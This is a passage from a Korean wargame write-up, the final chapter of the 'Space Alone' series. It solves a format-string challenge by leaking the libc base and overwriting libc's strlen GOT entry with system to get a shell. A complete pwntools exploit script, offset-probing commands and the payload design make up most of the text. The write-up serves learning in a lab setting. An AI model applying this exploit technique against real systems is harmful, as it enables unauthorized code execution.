문제는 어디를 바꾸느냐다. 바이너리는 Full RELRO에 PIE라 GOT를 못 쓴다. 그런데 libc도 하나의 프로그램이라 자기 GOT를 갖고 있고, 우분투 22.04의 libc는 Partial RELRO로 빌드돼 있다. `puts`가 `strlen`을 부를 때 보는 것은 libc 자신의 GOT다. 주석의 "writable place"가 여기다.

### 릭: main의 리턴 주소는 몇 번째인가

`%1$p`부터 네 개씩 찍어 봤다. 처음에는 결과 줄을 `grep "Invalid"`로 골랐다가 값이 하나도 안 보였다. 입력 끝의 개행 때문에 값은 `!Invalid!`의 윗줄에 찍히는데 아랫줄만 골랐던 것이다. `-B1`로 윗줄을 잡았다.

```
$ for i in 1 5 9 13 17 21 25; do printf "%%$i\$p.%%$((i+1))\$p.%%$((i+2))\$p.%%$((i+3))\$p\n" | ./final | grep -a -m1 -B1 "Invalid" | head -1 | sed "s/^/[$i~$((i+3))] /"; done
[1~4] Your ID : 0x55a9fcf0310a.0x44.0xffffffff.0xa
[5~8] Your ID : 0x7fc707489040.0x7fff640e2448.0x100000000.(nil)
[9~12] Your ID : 0x3ffffffff.0x6363617620726f46.0x746e45202c656e69.0x5420656e4f207265
[13~16] Your ID : 0x20656d69.0x31252e7024333125.0x243531252e702434.0xa70243631252e70
[17~20] Your ID : (nil).(nil).(nil).(nil)
[21~24] Your ID : (nil).(nil).(nil).(nil)
[25~28] Your ID : (nil).(nil).(nil).(nil)
```

이 출력에서 `main`의 스택 배치가 읽힌다. 6번째부터가 스택이다.

- 10~13번째의 `0x6363617620726f46…`은 "For vacc…"라는 글자다. `welcome[28]`이다.
- 14번째의 `0x31252e7024333125`는 "%13$p.%1"이다. 내가 넣은 입력이니 `id_number[64]`가 14번째에서 시작해 21번째까지다.
- 그 뒤 64바이트, 22~29번째가 `password[0x40]`이다.

이 순서대로 세면 30번째가 정렬용 빈칸, 31번째가 카나리, 32번째가 저장된 rbp, 33번째가 `main`의 리턴 주소다. 28번째까지만 찍어서 못 본 것이었다.

```
$ printf '%%31$p.%%33$p\n' | ./final | grep -a -m1 -B1 "Invalid" | head -1
Your ID : 0x2f1ba9c1f6dd6800.0x7fd210b55d90
```

31번째는 `00`으로 끝나는 무작위 값(카나리)이고, 33번째는 `d90`으로 끝난다. Chapter 6에서 본 `__libc_start_call_main` 복귀 주소(오프셋 `0x29d90`)다. `%33$p` 하나로 libc 베이스를 얻는다.

### fprintf 쪽 오프셋: 보이지 않는 출력을 보이게

(B)의 출력은 화면에 안 나온다. 하지만 `access.log`는 홈에 있고 내가 읽을 수 있다. 파일을 비우고, ID `Doctor`에 `AAAAAAAA`와 `%p` 서른 개를 비밀번호로 넣은 다음 파일을 열어 봤다.

```
$ : > access.log; (printf 'Doctor\n'; sleep 0.3; python3 -c "print('AAAAAAAA'+'.%p'*30, end='')") | ./final > /dev/null; cat access.log
*** stack smashing detected ***: terminated
Aborted (core dumped)
   Doctor   : AAAAAAAA.0x7ffec3abce00.0x56077d360052.0x20.0x56079dd2e480.0x200000000.0x7ffec3abce00.0x7ffec3abcf68.0xffffffff7d35f5c8.0x7ffec3abce50.0x56077d35f7d8.0x7ffec3abcf68.0x100000000.(nil).0x2ffffffff.0x6363617620726f46.0x746e45202c656e69.0x5420656e4f207265.0x20656d69.0xa726f74636f44.(nil).(nil).(nil).(nil).(nil).(nil).(nil).0x4141414141414141.0x252e70252e70252e.0x2e70252e70252e70.0x70252e70252e7025 -> Incorrect!
...
```

`0x4141414141414141`은 27번째다. 19번째의 `0xa726f74636f44`는 "Doctor\n"으로 `id_number`이고, 거기서 8칸 뒤가 `password`라 앞에서 읽은 배치와 맞는다. `printf` 때(22번째)와 번호가 다른 것은 `check_passwd`의 스택 프레임이 사이에 끼고, `fprintf`는 첫 인자가 파일 포인터라 레지스터에 실리는 인자가 하나 줄기 때문이다.

같은 줄이 세 번 기록됐는데, 파이프가 닫혀 `read`가 0을 돌려주면서 남아 있던 `password`가 세 번 쓰인 것이다. `stack smashing detected`는 98바이트가 `password[0x40]`을 넘어 카나리를 덮어서 떴다. 실제 공격에서는 `main`이 리턴하기 전에 셸이 뜨므로 문제가 되지 않는다.

### libc 안의 strlen GOT 찾기

`puts`가 `strlen`을 부르는 자리를 디스어셈블에서 따라갔다. libc 안의 `puts`는 PLT 스텁을 거쳐 점프하고, 그 스텁이 읽는 칸이 덮을 곳이다.

```
$ L=/lib/x86_64-linux-gnu/libc.so.6; A=$(objdump -d $L --disassemble=_IO_puts | grep -m1 "ABS" | awk '{print $(NF-1)}'); echo "plt stub = 0x$A"; objdump -d $L --start-address=0x$A --stop-address=$((0x$A+16)) | grep jmp
plt stub = 0x28490
   28494:       f2 ff 25 fd 1b 1f 00    bnd jmp *0x1f1bfd(%rip)        # 21a098 <_GLOBAL_OFFSET_TABLE_+0x98>
```

libc 베이스 + `0x21a098`이 그 칸이다.

### 페이로드

제한은 100바이트다.

| 위치 | 내용 | 인자 번호 |
|---|---|---|
| 0~15 | `/bin/sh;#AAAAAAA` | 27, 28 |
| 16~ | `%…c%…$hn` 지시들과 GOT 주소들 | 29~ |

맨 앞 16바이트는 나중에 `system`이 실행할 명령이다. `system`은 `password` 전체를 셸에 넘기는데, 뒤에는 포맷 지시와 주소 바이트가 줄줄이 붙어 있다. 그 안에 괄호나 따옴표에 해당하는 바이트가 섞이면 셸이 문법 오류를 내고 `/bin/sh`조차 실행하지 않을 수 있다. 그래서 `/bin/sh;` 바로 뒤에 `#`을 붙여 나머지를 주석으로 만들었다. 뒤의 `A` 일곱 개는 16바이트를 맞추는 용도다.

`fprintf`는 이 16글자도 그대로 출력하므로, `%n`이 쓰는 값을 계산할 때 이미 16글자가 나갔다는 것을 넣어야 한다. pwntools의 `fmtstr_payload`에는 `numbwritten=16`으로 알려 준다.

쓰는 값은 `system` 주소의 아래 6바이트만이다. 64비트 주소의 위 2바이트는 원래 0이고 `strlen` 칸에 들어 있던 주소도 마찬가지라 건드릴 필요가 없다. `%hn` 세 번이면 된다. 8바이트를 전부 쓰게 하면 `%hn`이 네 번이 되어 100바이트에 빠듯하다. 6바이트로 줄이니 80바이트가 나왔다.

### 익스플로잇

1회차에 `%33$p`로 릭하고, 2회차에 `Doctor`로 들어가 페이로드를 넣는다. `fprintf`가 libc의 `strlen` 칸을 `system`으로 바꾸고, 비밀번호가 틀렸으니 곧바로 `puts(password)`가 불려 `system("/bin/sh;#…")`가 된다.

```python
from pwn import *
context.arch = "amd64"

libc = ELF("/lib/x86_64-linux-gnu/libc.so.6", checksec=False)
STRLEN_GOT = 0x21a098                  # libc 안의 strlen GOT (puts의 PLT 스텁이 읽는 칸)
p = process("./final")

# 1회차: printf(id_number)로 main의 리턴 주소 릭 (33번째 인자)
p.sendafter(b"Your ID : ", b"%33$p\n")
leak = int(p.recvline().strip(), 16)
base = leak - libc.libc_start_main_return
system = base + libc.sym["system"]
log.success(f"leak = {leak:#x}, libc base = {base:#x}, system = {system:#x}")
assert base & 0xfff == 0

# 2회차: Doctor -> fprintf(access_log, passwd)로 libc strlen GOT <- system
prefix  = b"/bin/sh;#AAAAAAA"          # 16바이트 = 인자 27, 28. '#' 뒤는 셸이 무시한다
payload = prefix + fmtstr_payload(29, {base + STRLEN_GOT: p64(system)[:6]},
                                  numbwritten=len(prefix), write_size="short")
log.info(f"payload length = {len(payload)}")
assert len(payload) <= 100             # read(0, passwd, 100)

p.sendafter(b"Your ID : ", b"Doctor\n")
p.sendafter(b"Password : ", payload)   # 직후 puts(password) -> strlen -> system
p.interactive()
```

![ex.py 실행: 릭이 d90으로, libc base가 000으로 끝나고 payload length = 80. 셸에서 status가 UID 511, All clear!!를 찍는다](/writeups/sa-ch10-shell.png)

`status`가 `UID: 511`과 `All clear!!`를 찍었다.

### 엔딩

익스플로잇 셸을 나온 뒤에 `./get_vaccine`을 실행했더니 `:(`만 나왔다. 원래 셸은 uid가 510이라 `getuid() != 511` 검사에 걸린 것이다. 익스플로잇을 다시 돌려 `epilogue` 권한의 셸 안에서 실행하니 엔딩이 나왔다.

![get_vaccine이 출력한 엔딩 화면: Environment Developer, Special Thanks mongii(LOB), Thank you for playing](/writeups/sa-ending.png)

---

## 돌아보며

다섯 챕터를 한 줄씩 적으면 이렇다.

| 챕터 | 바이너리 | 넘은 방법 |
|---|---|---|
| 6 | `prob` | `puts`로 카나리와 libc를 읽고, 카나리를 되돌려 놓은 ret2libc |
| 7 | `got` | `wire[-12]`로 `__stack_chk_fail@got`을 `ret`로 바꾼 뒤 2단계 ROP |
| 8 | `fsb` | `%4694c%10$hn`으로 `strstr@got`을 flag 출력 함수로 |
| 9 | `pivot` | 저장된 rbp를 `.bss`로 돌려 `read`를 다시 타고, `leave; ret`으로 피벗 |
| 10 | `final` | `%33$p` 릭, `fprintf` FSB로 libc의 `strlen` GOT를 `system`으로 |

오프셋은 이번에도 소스로 세면 틀렸다. Chapter 6의 `hidden`은 마지막에 선언됐는데 가장 낮은 주소에 있었고, Chapter 7의 리턴 주소는 0x108이 아니라 0x118이었다. `lea rax,[rbp-0x…]` 한 줄을 보는 것이 가장 빨랐다.

스크립트를 짜기 전에 셸에서 한 단계씩 손으로 확인한 것이 도움이 됐다. `printf`와 `xxd`로 카나리 일곱 바이트를 직접 보고, 같은 300바이트에 `stack smashing detected`가 뜨는 경우와 안 뜨는 경우를 나란히 놓고, `access.log`를 열어 27번째 자리를 세고 나면 스크립트에 들어가는 숫자마다 출처가 있다. 다섯 챕터 모두 스크립트는 첫 실행에 통과했다.

반대로 손으로 확인하는 명령 자체에서 여러 번 틀렸다. `xxd` 줄 번호를 세 번 잘못 짚었고, `grep`으로 엉뚱한 줄을 골라 릭 값이 없는 줄 알았고, 28번째까지만 찍어 33번째에 있던 리턴 주소를 놓쳤다. 출력에서 값을 찾을 때는 줄 번호나 고정 범위보다 `grep -A1 "4242"`처럼 내용으로 잡는 편이 덜 틀린다.

1편의 Basic BOF에서 시작한 Space Alone은 여기까지다.
